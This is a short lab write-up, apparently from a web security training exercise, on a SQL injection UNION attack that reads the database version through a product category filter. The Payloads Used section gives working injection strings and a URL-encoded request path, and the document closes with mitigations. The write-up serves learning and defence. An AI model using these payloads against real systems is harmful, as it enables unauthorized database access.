# SQL Injection - Querying Database Version on MySQL/Microsoft

## Vulnerability Name

SQL injection UNION attack to retrieve the database version.

## Description

The product category filter was vulnerable to SQL injection. The `category` parameter was inserted into a backend SQL query without safe parameterization, allowing a `UNION SELECT` payload to append attacker-controlled rows to the product listing.

## Exploitation Steps

1. Captured the category filter request in Burp Proxy and sent it to Repeater.
2. Confirmed the query returned two columns and that one column rendered text.
3. Inserted a `UNION SELECT` payload returning `@@version`.
4. Verified the database version string appeared in the response.
5. Confirmed the lab banner changed to `Solved`.

## Payloads Used

Column/text probe:

```text
' UNION SELECT 'abc','def'#
```

Final payload:

```text
' UNION SELECT @@version, NULL#
```

Request path used:

```text
/filter?category=%27+UNION+SELECT+@@version,+NULL%23
```

## Mitigation Techniques

1. Use parameterized queries for all SQL statements.
2. Avoid string concatenation when building SQL with user-controlled input.
3. Enforce allow-list validation for category names.
4. Use a database account with minimal read privileges.
5. Monitor for SQL syntax errors and anomalous query patterns.

## Key Learnings

Before extracting data with `UNION SELECT`, first confirm the number of returned columns and which columns can render text. Payload encoding matters: in this lab, spaces had to be sent as query separators, while the comment marker was URL-encoded as `%23`.
